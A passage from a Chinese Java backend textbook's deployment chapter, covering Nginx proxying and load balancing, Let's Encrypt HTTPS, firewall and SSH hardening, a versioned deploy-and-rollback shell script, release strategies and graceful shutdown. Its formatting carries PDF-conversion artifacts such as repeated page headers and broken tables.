**修复（Fix）**：先优化接口（第 59 章）；确实需要长时间运行的任务改成异步：接口立即返回 202 和任 务编号，客户端轮询结果（第 57 章）；只为这一个 `location` 单独调大超时，而不是把全局超时改成几 分钟；写操作接口用幂等键防止重复提交（第 57 章）。

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

### 预防（Prevention）：超时要成链设计：客户端超时 \> Nginx 读超时 \> 应用内调用下游的超时，越靠 近后端越短，否则上游已经放弃，下游还在白白工作。

|  | **502 Bad Gateway** | **504 Gateway Time-out** |
| --- | --- | --- |
| 含义 | 从上游拿不到有效响应 | 等上游响应超时 |
| 典型原因 | 应用没启动、端口错、进程崩溃、连接被重置 | 接口太慢、超时太短、后端排队 |
| 后端是否处理了请求 | 通常没有（连接失败）或处理到一半 | 很可能还在处理，甚至已经成功 |
| 第一步 | 看错误日志的 `upstream` ，直接 curl 后端 | 看访问日志的 `urt` ，查慢 SQL 和线程池 |

### 52.9.7 gzip 压缩

### 在 `http` 或 `server` 块中开启 gzip：

**Nginx**

`gzip` `on`; ` gzip_types      application/json text/css application/javascript;    `` # text/html  `_默认就压缩_ `gzip_min_length` `1k`;

`gzip_vary` `on`; _# 响应加_`  Vary: Accept-Encoding `_，避免缓存把压缩版给不支持的客户端_

笔者请求商品列表接口，未开启时响应体 1098 字节；开启后响应头出现 `Content-Encoding: gzip` 和 `Vary:` `Accept-Encoding` ，传输的字节数降到 426（真实测量，默认压缩级别 `gzip_comp_level 1` ；调到 5 时为 402）。还有一个意外发现：只有约 100 字节的单个商品接口也被压缩了， `gzip_min_length` 没有起作用。 原因是 Spring Boot 的 JSON 响应使用分块传输（ `Transfer-Encoding: chunked` ），没有 `Content-Length` 头，而 Nginx 只能依据 `Content-Length` 判断长度。图片、压缩包这类已经压缩过的内容不要再加进 `gzip_types` ，只会白白消耗 CPU。

### 52.9.8 upstream 负载均衡

### `upstream` 中写多个 `server` ，Nginx 就会把请求分给它们：

| **策略** | **写法** | **适用场景** |
| --- | --- | --- |
| 轮询（默认） | 不写 | 各实例配置相同、应用无状态 |
| 加权轮询 | `server ... weight=3;` | 机器配置不同，或灰度时只给新版本少量流量 |
| 最少连接 | `least_conn;` | 请求耗时差异大 |
| 按客户端 IP 哈希 | `ip_hash;` | 需要同一用户落到同一实例（应尽量避免） |
| 按指定键一致性哈希 | `hash $request_uri consistent;` | 按 URL 分片缓存 |

笔者启动了两个实例（18052 和 18252），连续请求 6 次诊断接口， `instance` 依次为 `port-18052` 、 `port-` `18252` 、 `port-18052` 、 `port-18252` 、 `port-18052` 、 `port-18252` （真实输出），这就是轮询。负载均衡要求应 用**无状态**：登录状态放在 JWT 或 Redis 中（第 41、45 章），上传的文件放在对象存储中，任何一个实例都 能处理任何一个请求。

### 开源版 Nginx 的健康检查是被动的： `max_fails=1 fail_timeout=10s` （默认值）表示在 10 秒内失败 1 次，

### 就把这个实例标记为不可用 10 秒，期满后再试。失败的请求会按 `proxy_next_upstream` （默认 `error` `timeout` ）交给下一个实例。笔者停掉其中一个实例时，错误日志依次出现 `connect() failed ... while`

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

connecting to upstream 和 upstream server temporarily disabled while connecting to upstream ，而用 户拿到的是 200，访问日志记录了这次重试（真实输出）：

"GET /api/products/1 HTTP/1.1" 200 113 rt=2.038 urt=2.031, 0.007 up=127.0.0.1:18252, 127.0.0.1:18052

up 中的两个地址说明先尝试了 18252，失败后转到 18052。（Windows 上连接被拒绝要重试约 2 秒才报 错，所以这一次的 urt 是 2.031 秒；在 Linux 上几乎是立即失败。）

重试有边界：POST 这类非幂等请求一旦发给了上游，就不会再转给下一个实例，GET 则会。笔者在一个 GET 慢请求处理到一半时用 taskkill /F （相当于 kill -9 ）杀掉它所在的实例，Nginx 记录 WSARecv() failed (10054: An existing connection was forcibly closed by the remote host) while reading response header from upstream 后把请求转给了另一个实例，那里的日志出现了同一个请求的 slow request started ：**同一个请求被执行了两次**（第二次又碰上 5 秒读超时，用户最终拿到 504）。“GET 不能有副作 用”不只是 REST 的教条（第 27 章），代理的自动重试会让它真的发生两次。

### 52.9.9 nginx -t 与 reload

改完配置，先用 nginx -t 检查语法和引用的文件。笔者验证的真实输出：

nginx: the configuration file .../conf/nginx.conf syntax is ok nginx: configuration file .../conf/nginx.conf test is successful

几种常见错误的真实报错（路径已缩短）：

nginx: \[emerg\] invalid number of arguments in "proxy\_pass" directive in .../minimall.conf:12 nginx: \[emerg\] unknown directive "proxy\_http\_versoin" in .../minimall.conf:12

nginx: \[emerg\] host not found in upstream "minimall\_backen" in .../minimall.conf:11 nginx: \[emerg\] invalid parameter "keepalive" in .../minimall.conf:3

第一条是 proxy\_pass 那一行漏了分号，Nginx 把下一行也当成了参数；第二条是拼写错误；第三条是 upstream 名字写错，Nginx 把它当成了主机名去解析；第四条是 server 127.0.0.1:18252 后面漏了分号， 下一行的 keepalive 被当成了 server 的参数。报错都给出了文件和行号，但要留意“真正的错误常常在报 错行的上一行”。

检查通过后，用 **reload** 而不是 restart 让配置生效：

**Shell**

sudo nginx -t && sudo systemctl reload nginx

reload 时 master 进程重新读取配置，用新配置启动新的 worker，旧的 worker 处理完手头的请求后退出， 正在处理的请求不会被中断（旧 worker 上空闲的长连接会被关闭，客户端重新建立连接即可）。如果新配置 有错，reload 不会生效：笔者故意在配置中漏掉一个分号再执行 nginx -s reload ，命令报 nginx: \[emerg\] unexpected "}" in .../minimall.conf:4 并以 1 退出，而 Nginx 继续用旧配置正常响应（请求仍返回 200）。restart 则是先停后启，配置有错时 Nginx 就再也起不来了。

**最佳实践** **修改 Nginx 配置的固定流程** 备份当前配置（或者配置本身就在 Git 里）→ 修改 → sudo nginx -t → sudo systemctl reload nginx → 用 curl -I 验证关键路径 → tail -f /var/log/nginx/minimall.error.log 观察几分钟。永

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

### 远不要跳过 `nginx -t` ，也不要在高峰期用 restart。

| **52.10 域名与 HTTPS**  | **SHOULD KNOW** |
| --- | --- |
| **52.10.1 DNS 与 A 记录** |  |
| 用户记不住 `203.0.113.10` 这样的 IP，所以要买一个域名，再在域名服务商的控制台添加 | **DNS 记录**（第 2.4 |

### 节讲过解析过程）：

| **主机记录** | **类型** | **记录值** | **TTL** | **效果** |
| --- | --- | --- | ---: | --- |
| @ | A | `203.0.113.10` | 600 | `minimall.example.com` 指向服务器的公网 IPv4 |
| `www` | CNAME | `minimall.example.com` | 600 | `www` 是主域名的别名 |
| @ | AAAA | IPv6 地址 | 600 | 有 IPv6 时添加 |

### A 记录把域名指向 IPv4 地址，CNAME 把域名指向另一个域名（接入 CDN 时常用），TTL 是各级 DNS 服 务器缓存这条记录的秒数。添加后在本机验证（示例输出）：

**Shell**

```
dig +short minimall.example.com
203.0.113.10
```

### 计划迁移服务器时，提前一两天把 TTL 调小到 60 秒，切换后旧记录很快失效；平时用 600 秒或更长，减少 解析请求。在中国大陆的云服务器上用域名对外提供网站服务，还需要先完成 ICP 备案，否则云厂商会拦截 该域名在 80/443 端口上的访问。

## 52.10.2 用 certbot 申请 Let's Encrypt 证书

### HTTPS 需要一张由受信任的证书颁发机构（CA）签发、与域名匹配的证书（第 26.14 节）。Let's Encrypt

### 是免费的公益 CA，用 ACME 协议自动签发证书；certbot 是它推荐的客户端。最常用的 HTTP-01 验证方式 要求：域名已经解析到这台服务器，并且 80 端口能从公网访问，因为 Let's Encrypt 会来访问 `http://`域 名`/.well-known/acme-challenge/`随机文件名 ，以确认你确实控制着这台服务器。

### 配套工程采用 webroot 方式，好处是 Nginx 配置始终由你自己管理（示例，Ubuntu 24.04）：

**Shell**

```
sudo apt install -y certbot
sudo mkdir -p /var/www/certbot
```

` # 1.  `_先部署只有_`  HTTP  `_的配置（含_`  /.well-known/acme-challenge/  `_这个_`  location `_），_`reload Nginx` ` # 2.  `_申请证书；_` --deploy-hook  `_让每次续期成功后自动_`  reload Nginx `

```
sudo certbot certonly --webroot -w /var/www/certbot -d minimall.example.com \     --deploy-hook "systemctl reload nginx"
Requesting a certificate for minimall.example.com
Successfully received certificate.
Certificate is saved at: /etc/letsencrypt/live/minimall.example.com/fullchain.pem
Key is saved at:         /etc/letsencrypt/live/minimall.example.com/privkey.pem
```

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

This certificate expires on 2027-01-31. These files will be updated when the certificate renews.

Certbot has set up a scheduled task to automatically renew this certificate in the background.

（示例输出）拿到证书后再换上 HTTPS 版本的 minimall.conf 。顺序不能反：笔者在验证时故意让 ssl\_certificate 指向一个不存在的文件， nginx -t 的真实报错是 nginx: \[emerg\] cannot load certificate ".../certs/not-exist.crt": BIO\_new\_file() failed (SSL: error:80000002:system library::No such file or directory ...) ，证书还没申请就上 HTTPS 配置，Nginx 根本起不来。也可以执 行 sudo certbot --nginx -d minimall.example.com ，由 certbot 直接修改 Nginx 配置，代价是配置中多出 它生成的内容。

Let's Encrypt 的证书有效期目前是 90 天，并且已经宣布会逐步缩短；它也不再发送到期提醒邮件，所以**续** **期必须自动化**。通过软件包安装时，certbot 会注册一个 systemd 定时器（ systemctl list-timers \| grep certbot 可以看到），每天检查两次，默认在到期前 30 天左右自动续期。用 sudo certbot renew --dry-run 演练一次续期流程，并在第 54 章的监控中加上“证书剩余天数”告警。

## 52.10.3 HTTPS 配置、HTTP 跳转与 HSTS

### 配套工程的 deploy/nginx/minimall.conf 中与 HTTPS 有关的部分：

**deploy/nginx/minimall.conf（节选）** **Nginx**

server { listen 80;

 listen \[::\]:80; server\_name minimall.example.com;

 location /.well-known/acme-challenge/ { root /var/www/certbot; _# 证书续期验证仍然走 HTTP_

 } location / {

 return 301 https://$host$request\_uri; _# 其余请求一律跳转 HTTPS_ }

}

server { 

| listen | 443 ssl; |  |
| --- | --- | --- |
| listen |  \[::\]:443 |  ssl; |
| http2 | on; |  |

 server\_name minimall.example.com;

 ssl\_certificate /etc/letsencrypt/live/minimall.example.com/fullchain.pem; ssl\_certificate\_key /etc/letsencrypt/live/minimall.example.com/privkey.pem;

 ssl\_protocols TLSv1.2 TLSv1.3; _# ……其余见配套文件：日志、上传上限、gzip（52.9.7 节）、/api/、/actuator/ 与静态文件_ }

笔者把这份配置中的证书路径、日志路径、端口替换成验证环境的值（证书换成自签名证书），其余一字不改 地交给 Nginx 1.30.6， nginx -t 通过，并逐项验证（真实结果）： http:// 请求返回 301 ， Location: https://127.0.0.1/api/products/1 ； /.well-known/acme-challenge/test-token 返回了预先放好的文件内 容；HTTPS 访问商品接口返回正确的 JSON； /actuator/health 返回 404；诊断接口显示 remoteAddr 为真 实的客户端地址、 scheme 为 https ；商品列表的响应带 Content-Encoding: gzip 与 Vary: Accept- Encoding 。

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

**版本说明** **http2 的写法变了** Nginx 1.25.1 起用独立的 `http2 on;` 指令开启 HTTP/2，旧写法 `listen 443 ssl http2;` 已被弃用。 笔者用旧写法在 1.30.6 上执行 `nginx -t` ，配置仍能通过，但会给出真实的警告： `nginx: [warn] the` `"listen ... http2" directive is deprecated, use the "http2" directive instead` 。网上的大量教程 还是旧写法，照抄时留意。

HTTPS 稳定运行一段时间后，可以再加上 HSTS 响应头（第 26.14.3 节），告诉浏览器“以后只用 HTTPS 访问这个域名”：

**Nginx**

```
add_header Strict-Transport-Security "max-age=31536000" always;
```

HSTS 一旦被浏览器记住，在 `max-age` 到期之前，即使你想退回 HTTP 也做不到。建议先用较短的 `max-age` （例如一天）观察，确认所有子域名都支持 HTTPS 之后再延长。

### 52.11 云服务器部署实操 MUST KNOW

### 52.11.1 选购与初始化

AWS EC2、阿里云 ECS、腾讯云 CVM 的名字不同，概念是通用的：选**地域与可用区**（离用户近）、**实例规** **格**（MiniMall 加 Nginx，2 核 4 GB 起步）、**镜像**（Ubuntu 24.04 LTS 或 Rocky Linux 9）、**系统盘**、**公网** **IP**（或弹性 IP），以及服务器所在的**私有网络（VPC）**。生产数据库建议使用云厂商的托管 MySQL（自带备 份、主从和监控），与应用服务器放在同一个 VPC 内，只通过内网地址访问。

第一次登录后，先做几件事：

**Shell**

`sudo apt update && sudo apt upgrade -y` ` sudo adduser deploy && sudo usermod -aG sudo deploy     `_# 日常操作用的个人账号_

` timedatectl                                            `_# 确认系统时间与时区，_` NTP  `_同步正常_

### 52.11.2 安全组与防火墙：只开放 22、80、443

**安全组（Security Group）**是云平台在虚拟机外面的一层防火墙，规则在控制台配置。MiniMall 服务器的入 站规则只需要三条：

| **端口** | **来源** | **用途** |
| --- | --- | --- |
| 22/TCP | 你的办公网或家庭网络的 IP（ `/32` ） | SSH 管理 |
| 80/TCP | `0.0.0.0/0` | HTTP（跳转 HTTPS、证书验证） |
| 443/TCP | `0.0.0.0/0` | HTTPS |

8080、8081、3306、6379、5672、15672 一个都不能出现在公网规则里。暴露这些端口造成的事故非常常 见：没有密码的 Redis 被人写入 SSH 公钥或挖矿程序；MySQL 3306 每天承受成千上万次密码爆破； Actuator 的 `heapdump` 、 `env` 端点泄露密钥。服务器内部再用 `ufw` （Ubuntu）或 `firewalld` （Rocky）加 一层（示例）：

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

**Shell**

sudo ufw allow 22/tcp sudo ufw allow 80,443/tcp

sudo ufw enable _# 一定要先放行 22，再启用_ sudo ufw status

Status: active

To Action From -- ------ ---- 22/tcp ALLOW Anywhere

80,443/tcp ALLOW Anywhere 22/tcp (v6) ALLOW Anywhere (v6)

80,443/tcp (v6) ALLOW Anywhere (v6)

（示例输出）第三道防线在应用自己身上：生产配置的 server.address: 127.0.0.1 让 Tomcat 只监听回环 地址。笔者用 prod profile 启动后执行 netstat -ano \| grep LISTENING ，真实输出为 127.0.0.1:18052 和 127.0.0.1:18352 ，而第 30 章不设置这一项时看到的是 0.0.0.0:18030 （所有网卡）。即使安全组配错了， 外部也连不上应用端口。

## 52.11.3 SSH 加固

### 密码登录会被全网的扫描程序不停地尝试，生产服务器只允许密钥登录：

**Shell**

_# 在你自己的电脑上生成密钥对（Windows PowerShell 中同样可用）_ ssh-keygen -t ed25519 -C "you@example.com"

_# 把公钥追加到服务器的 ~/.ssh/authorized\_keys_ ssh-copy-id -i ~/.ssh/id\_ed25519.pub deploy@203.0.113.10

### 确认能用密钥登录之后，再关闭密码登录和 root 登录：

**/etc/ssh/sshd\_config.d/00-hardening.conf**

PasswordAuthentication no KbdInteractiveAuthentication no

PermitRootLogin no PubkeyAuthentication yes

**Shell**

sudo sshd -t _# 检查配置语法_ sudo sshd -T \| grep -E '^(passwordauthentication\|permitrootlogin)'

sudo systemctl restart ssh _# Rocky Linux 上服务名是 sshd_

permitrootlogin no passwordauthentication no

### （示例输出）文件名以 00- 开头是有原因的： sshd\_config 在开头引入 sshd\_config.d/\*.conf ，同一个配

### 置项以第一次出现的值为准，而云镜像常常带一个 50-cloud-init.conf ，里面可能写着 PasswordAuthentication yes 。你的文件排在它前面才能生效， sshd -T 打印的是最终生效的值，以它为 准。

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

**常见错误** **改完 SSH 配置，把自己锁在了门外**

**错误写法**：在唯一的 SSH 会话中关闭了密码登录并重启 sshd，却没有先确认密钥登录可用；或者先执

行了 `ufw enable` ，没有放行 22 端口。

**后果**：当前会话一断开，就再也登录不上，只能通过云控制台的“远程连接（VNC）”救急，甚至重装 系统。

**正确写法**：修改 SSH 和防火墙配置时，始终**保持一个已经登录的会话不关**，另开一个新终端测试能否登

录； `ufw` 先 `allow 22/tcp` 再 `enable` ；改之前在云控制台确认救急登录的方式。

### 52.11.4 从零到上线：完整步骤

把前面各节串起来，第一次上线 MiniMall 的步骤是：

1. **安装 JDK 21**： `sudo apt install -y openjdk-21-jre-headless` （或 Adoptium 软件源中的 Temurin 21）， `java -version` 确认。
2. **创建用户与目录**： `minimall` 系统用户、 `/opt/minimall/releases` 、 `/etc/minimall` （52.6.3 节）。
3. **准备数据库**：托管 MySQL 上建库 `minimall` ，按 52.4.1 节创建应用、迁移、备份三个账号。
4. **写环境文件**： `/etc/minimall/minimall.env` ，权限 600（52.3.2 节）。
5. **上传并发布**：本机 `scp target/minimall-1.0.0.jar deploy@203.0.113.10:/tmp/` ，服务器上 `sudo`

`/opt/minimall/bin/deploy.sh /tmp/minimall-1.0.0.jar 1.0.0` （52.12.2 节）。

6. **配置 Nginx**：先 HTTP 版本，申请证书后换 HTTPS 版本， `nginx -t` 后 reload（52.9、52.10 节）。
7. **验证**：服务器上 `curl -s http://127.0.0.1:8081/actuator/health/readiness` 与 `/actuator/info` （确认 版本），本机浏览器访问 `https://minimall.example.com/api/products/1` ，最后按 52.14 节的清单逐项 检查。

**调试训练** **本地一切正常，服务器上就是访问不了**

**现象（Symptom）**：jar 在本地 `java -jar` 运行正常；上传到服务器启动后，浏览器访问域名一直转 圈，最终超时。

**错误信息（Error Message）**：浏览器显示“无法访问此网站，连接超时”，没有任何 HTTP 状态码。 登录服务器查看，应用自己的日志中还有一段（笔者在本机复现“忘记激活 prod”时的真实输出，节 选）：

```
INFO ... c.example.minimall.MiniMallApplication : No active profile set, falling back to 1 default    profile: "dev"
...
Message    : Communications link failure
Caused by: java.net.ConnectException: Connection refused: getsockopt
```

**可能原因（Possible Causes）**：从内到外依次是：1. 应用没起来（例如没激活 prod，按 dev 去连 `localhost:3306` ）；2. 应用只监听了 `127.0.0.1` ，而 Nginx 没配好；3. 服务器内的防火墙没放行 80/443；4. 云安全组没放行；5. DNS 没指向这台服务器。

**排查过程（Investigation）**：**从里往外，一层一层确认**。1. `systemctl status minimall` 、 `journalctl` `-u minimall -n 100` ：应用是否在运行、profile 是否是 prod。2. `ss -tlnp | grep -E '8080|8081'` ： 监听在哪个地址。3. 在服务器上 `curl -i http://127.0.0.1:8080/api/products/1` ：应用本身能否响

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

应。4. 在服务器上 `curl -i -H 'Host: minimall.example.com' http://127.0.0.1/api/products/1` ： Nginx 能否转发。5. `sudo ufw status` ：防火墙。6. 从自己电脑 `Test-NetConnection 203.0.113.10 -` `Port 443` （或 `nc -zv` ）：能连通说明安全组放行了，连接超时多半是安全组。7. `dig +short` `minimall.example.com` ：解析是否正确。哪一层第一次失败，问题就在哪一层。

**根本原因（Root Cause）**：本例有两个问题叠加：环境文件中漏了 `SPRING_PROFILES_ACTIVE=prod` ，应 用按 dev 启动后连不上本机数据库而退出；修好之后访问依然超时，原因是安全组只放行了 22 端口。 “连接超时”（而不是“连接被拒绝”）通常意味着数据包被防火墙或安全组丢弃了。 **修复（Fix）**：环境文件补上 `SPRING_PROFILES_ACTIVE=prod` 并重启服务；安全组添加 80、443 的入站 规则。

**预防（Prevention）**：把“从里往外”的检查写进上线清单；部署脚本在启动前检查环境文件中的必需 项；新服务器的安全组用模板创建，不要每次手工添加。

### 52.12 部署方式对比与发布策略 SHOULD KNOW

### 52.12.1 四种部署方式

| **方式** | **做法** | **可重复性** | **回滚** | **适用阶段** |
| --- | --- | --- | --- | --- |
| 手动 jar | scp 上传、手工重启 | 低，依赖操作者 | 手工找旧 jar | 第一次上线、学习 |
| 部署脚本 | 版本目录 + 健康检查 + 自动回滚 | 中 | 切换链接，秒级 | 单台或少量服务器 |
| DockerCompose | 镜像 + `compose.yaml` | 高，环境一起打包 | 换回旧镜像标签 | 多个服务、一台或几台机器 |
| CI/CD 自动化 | 合并即构建、测试、发布（第 53章） | 最高 | 一键重新发布旧版本 | 团队协作的常态 |

### 52.12.2 部署脚本：版本目录与 current 链接

脚本化部署的核心是一个目录约定：每个版本放在自己的目录里， `current` 是指向正在运行版本的符号链 接，systemd 永远启动 `current/minimall.jar` ：

```
/opt/minimall/
├── current -> /opt/minimall/releases/1.0.1
├── releases/
│   ├── 1.0.0/minimall.jar
│   └── 1.0.1/minimall.jar└── bin/
    ├── deploy.sh
    ├── rollback.sh
    └── backup-mysql.sh
```

发布就是“放进新目录、切换链接、重启、等健康检查”，回滚就是“把链接切回去、重启”。配套工程的 `deploy.sh` 核心部分如下（完整文件见配套源码）：

`deploy/scripts/deploy.sh`**（节选）** **Shell** _# 原子地切换_`  current `_：先建临时链接，再用_`  mv -T  `_覆盖（_` rename  `_是原子操作）_

```
switch_current() {
```

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

 ln -sfn "$1" "$APP\_HOME/current.tmp" mv -T "$APP\_HOME/current.tmp" "$APP\_HOME/current"

}

wait\_healthy() { local i

 for ((i = 1; i \<= HEALTH\_TIMEOUT; i++)); do if curl -fsS --max-time 2 "$HEALTH\_URL" \> /dev/null 2\>&1; then log "health check passed after ${i}s"

 return 0 fi

 sleep 1 done

 log "health check still failing after ${HEALTH\_TIMEOUT}s" return 1

}

main() { _# ……参数检查、check\_env\_file（练习 52-10）、复制 jar 到 releases/版本号/ 省略_ if \[\[ -L "$APP\_HOME/current" \]\]; then

 previous=$(readlink -f "$APP\_HOME/current") fi

 switch\_current "$release" restart\_service _# 即 systemctl restart "$SERVICE"_ if wait\_healthy; then

 log "deploy $version succeeded" cleanup\_old\_releases

 return 0 fi

| log |  | "deploy $version |  FAILED" |  |
| --- | --- | --- | --- | --- |
| if |  |  \[\[ -n "$previous" |  \]\];  | then |
|  |  | log "rolling back to  |  | $previous" |

 switch\_current "$previous" restart\_service

 if wait\_healthy; then log "rollback succeeded, now running $(basename "$previous")" rm -rf -- "$release" _# 失败的版本不保留_ else

 log "rollback FAILED, manual intervention required" fi

 fi exit 1

}

HEALTH\_URL 默认指向 http://127.0.0.1:8081/actuator/health/readiness ：它包含数据库检查，52.3.3 节 那种“启动成功但连不上库”的版本也会被判为失败。 ln -sfn 本身是“先删后建”，中间有一瞬间 current 不存在；先建临时链接再 mv -T 覆盖，借助 rename 系统调用的原子性避免了这个空档。 本机没有 systemd，笔者用一个测试外壳在 Git Bash 中执行这个脚本：目录联接代替符号链接，“通过管理 端口触发优雅停机再启动新进程”代替 systemctl restart ，其余部分原样执行。依次发布 1.0.0、1.0.1，再 发布一个故意修改过 V1\_\_init.sql （只改了一行注释）的 1.0.2，真实输出（路径前缀已省略）：

$ sudo ./deploy.sh /tmp/minimall-1.0.0.jar 1.0.0 \[2026-11-02 09:46:29\] release 1.0.0 prepared, previous: none \[2026-11-02 09:46:38\] health check passed after 8s

\[2026-11-02 09:46:39\] deploy 1.0.0 succeeded $ sudo ./deploy.sh /tmp/minimall-1.0.1.jar 1.0.1

\[2026-11-02 09:46:39\] release 1.0.1 prepared, previous: .../opt/minimall/releases/1.0.0 \[2026-11-02 09:46:51\] health check passed after 8s

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线 `[2026-11-02 09:46:51] deploy 1.0.1 succeeded`

```
$ sudo ./deploy.sh /tmp/minimall-1.0.2.jar 1.0.2
[2026-11-02 09:48:09] release 1.0.2 prepared, previous: .../opt/minimall/releases/1.0.1[2026-11-02 09:48:48] health check still failing after 30s
[2026-11-02 09:48:48] deploy 1.0.2 FAILED
[2026-11-02 09:48:48] rolling back to .../opt/minimall/releases/1.0.1
[2026-11-02 09:49:00] health check passed after 9s
[2026-11-02 09:49:01] rollback succeeded, now running 1.0.1
```

1.0.2 因为 52.4.6 节的 checksum 校验失败而起不来，脚本等满 30 秒（测试时调小了超时）后自动切回 1.0.1， `/actuator/info` 显示的版本也回到了 `1.0.1` 。这个测试还抓到了初稿中的一个缺陷：最早写的是 `previous=$(readlink -f "$APP_HOME/current" || true)` ，第一次部署时 `current` 不存在， `readlink -f` 却 照样输出了路径，脚本误以为有版本可以回滚；现在先用 `[[ -L ... ]]` 判断。**部署脚本也是代码，同样需要** **测试**。

### 52.12.3 蓝绿部署

**蓝绿部署（Blue-Green Deployment）**准备两套完全相同的环境：蓝色运行当前版本、接收全部流量；绿 色部署新版本，充分验证后，在入口处一次性把流量切到绿色。出了问题，再切回蓝色。

蓝 环境 当前全部流量

1.0.0

用户流量 Nginx 或负载均衡 共享的 MySQL

绿 环境 验证通过后切换

1.0.1

优点是切换和回滚都是瞬间完成的，新版本可以在接入流量前被完整地验证；代价是需要双倍的资源。图中两 套环境共享同一个数据库，这意味着新版本的数据库迁移必须与旧版本兼容（52.4.9 节），否则“切回蓝 色”就不成立了。

### 52.12.4 滚动更新

**滚动更新（Rolling Update）**不准备整套新环境，而是逐个替换实例：摘下一个、升级、确认健康、放回， 再处理下一个。笔者用 Nginx 加两个实例做了一次真实演练：一边每 0.2 秒发一个请求，共 200 个；一边依 次优雅停止 18252、启动“新版本”、等健康检查通过，再对 18052 做同样的事。结果 200 个请求全部返 回 200。其中 4 个请求耗时 0.77～2.13 秒：两个的访问日志中有两个上游地址，就是 52.9.8 节看到的“连 接被拒绝、转给另一个实例”的重试；另外两个是新实例启动后收到的第一个请求，日志显示 `DispatcherServlet` 正是在这个请求到来时才初始化，大量的类也是这时第一次加载。所以有的团队会在健康 检查通过后、正式接流量前，先对新实例发几个“预热”请求。

这次演练能全部成功，还有一个容易被忽略的条件：两次替换之间隔得足够久。笔者复核时用配套工程的配置 （ `max_fails=3 fail_timeout=10s` ）重做，唯一的区别是 18252 的健康检查一通过就立即去停 18052，结果 200 个请求中有 3 个得到 502，错误日志为 `no live upstreams while connecting to upstream` 。原因在于 被动健康检查：18252 停机期间连续失败 3 次，被标记为“10 秒内不可用”，它已经恢复了，Nginx 却要等 `fail_timeout` 期满才会再试；这时 18052 也停了，Nginx 手里没有可用的实例。在两次替换之间多等 11 秒

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

再做，200 个请求又全部成功。所以脚本化的滚动更新，要么在实例之间等待超过 `fail_timeout` ，要么像

52.13.2 节说的那样先把实例从 `upstream` 中摘掉并 reload，不能只看应用自己的健康检查。 滚动更新的成本最低，Kubernetes 的 Deployment 默认就采用这种方式。它要求新旧两个版本能同时在 线：接口要向后兼容，数据库迁移要兼容旧代码，消息格式也要兼容（第 47 章）。

### 52.12.5 金丝雀发布

**金丝雀发布（Canary Release）**先让一小部分流量走新版本，观察错误率和延迟，没问题再逐步放大。用 Nginx 的权重就能实现最简单的版本：

**Nginx**

`upstream minimall_backend {` `server` `127.0.0.1:8080 weight=9`; _# 旧版本，约_`  90%  `_的流量_

 `server` `127.0.0.1:8082 weight=1`; _# 新版本，约_`  10%  `_的流量_ }

判断“没问题”需要监控数据（第 54 章）：如果新版本实例的 5xx 比例或 P99 延迟明显高于旧版本，立即 把它的权重降为 0。

### 52.12.6 回滚策略

回滚不是一个按钮，而是四个层面的准备：

| **层面** | **怎样回滚** | **前提** |
| --- | --- | --- |
| 代码 | 切换 `current` 链接或镜像标签，重启 | 旧版本制品保留在服务器或制品库中 |
| 配置 | 恢复上一版配置文件或环境文件 | 配置在 Git 中有版本，环境文件改前有备份 |
| 数据库结构 | 不回退，旧代码直接运行在新结构上 | 迁移遵循扩展—收缩，向后兼容 |
| 数据 | 补偿脚本修正错误数据；最后手段是从备份恢复 | 有可用的备份并演练过（52.15 节） |

配套工程的 `rollback.sh` 复用 `deploy.sh` 的函数，不带参数时切回“除当前版本外最新的版本”，也可以指 定版本号。在同一个测试外壳中，先正常发布 1.0.3，再不带参数执行 `rollback.sh` ，真实输出：

```
$ sudo ./rollback.sh
[2026-11-02 09:49:50] rolling back: 1.0.3 -> 1.0.1
[2026-11-02 09:50:04] health check passed after 9s[2026-11-02 09:50:05] rollback succeeded
```

失败的 1.0.2 在自动回滚时已经被删除，所以“除当前版本外最新的版本”是 1.0.1。

**开发者思维** **先止血，再修复** 线上出现严重问题时，最常见的错误是“我知道哪里错了，给我十分钟改完重新发”。十分钟的修复往 往要加上构建、测试、发布的时间，还可能引入新的问题，用户在这期间持续受影响。先回滚到上一个 稳定版本，让服务恢复，再从容地定位根因、修复、按正常流程发布。能做到这一点的前提，正是本节 的版本目录、向后兼容的迁移和演练过的回滚脚本。

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

### 52.13 优雅停机与健康检查 SHOULD KNOW

## 52.13.1 优雅停机的过程

### 第 30.7.2 节介绍过，Spring Boot 3.4 起 server.shutdown 的默认值就是 graceful 。停止信号到来时发生

### 的事情：

systemd JVM Spring Boot Tomcat

SIGTERM

| 以 143 退出 | 运行关闭钩子，关闭应用上下文 | 开始优雅停机 |
| --- | --- | --- |
| 以 143 退出 |  | 开始优雅停机 |
| 以 143 退出 |  | 停止接受新连接，新请求被拒绝等待进行中的请求完成，最多 30 秒关闭连接池等资源 |

### Windows 上没有 SIGTERM ，笔者在验证时临时开放了 Actuator 的 shutdown 端点

### （ management.endpoint.shutdown.access=unrestricted ），它和 SIGTERM 走的是同一条关闭应用上下文的 路径。这个端点只用于实验，生产环境绝不能开启。先发出一个耗时 6 秒的请求，1 秒后触发停机，再立即发 一个新请求（真实输出）：

\[09:33:22\] trigger shutdown {"message":"Shutting down, bye..."}

\[09:33:24\] new request during shutdown: curl: (7) Failed to connect to 127.0.0.1:18252 after 0 ms: Could not connect to server {"instance":"port-18252","sleptSeconds":6}

slow request -\> HTTP 200, 6.049867s

### 应用日志（真实输出，节选）：

01:33:23.223Z \[Thread-1\] o.s.b.w.e.tomcat.GracefulShutdown : Commencing graceful shutdown. Waiting for active requests to complete

01:33:27.533Z \[exec-6\] c.e.m.controller.DiagnosticsController : slow request finished, seconds=6 01:33:27.595Z \[tomcat-shutdown\] o.s.b.w.e.tomcat.GracefulShutdown : Graceful shutdown complete

### 进行中的请求完整返回了 200，新请求被拒绝连接（这两行日志出现了两次，因为独立的管理端口有自己的

### Tomcat）。对照实验： SERVER\_SHUTDOWN=immediate 时进行中的请求立即失败，curl 报 curl: (52) Empty reply from server ，处理请求的线程抛出 java.lang.InterruptedException: sleep interrupted 。再把

